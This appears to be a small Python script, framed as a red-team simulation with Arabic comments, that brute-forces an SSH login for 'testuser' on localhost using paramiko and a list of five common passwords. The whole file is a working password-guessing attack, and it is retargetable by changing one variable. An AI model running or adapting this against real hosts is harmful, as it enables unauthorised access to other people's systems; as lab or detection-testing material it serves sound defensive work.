import paramiko
import time

TARGET_IP = "127.0.0.1" # جهازك المحلي
TARGET_USER = "testuser"
PASSWORDS = ["password", "admin", "root", "test", "123456"]

print("🔴 [RED TEAM] Starting Brute Force Simulation against 127.0.0.1...")

for pwd in PASSWORDS:
    try:
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        # محاولة الاتصال
        client.connect(TARGET_IP, username=TARGET_USER, password=pwd, timeout=2)
        print(f"✅ SUCCESS! Password found: {pwd}")
        client.close()
        break
    except paramiko.AuthenticationException:
        print(f"❌ Failed attempt with: {pwd}")
        time.sleep(0.5) # تأخير بسيط بين المحاولات
    except Exception as e:
        print(f"⚠️ Connection error: {e}")
        break
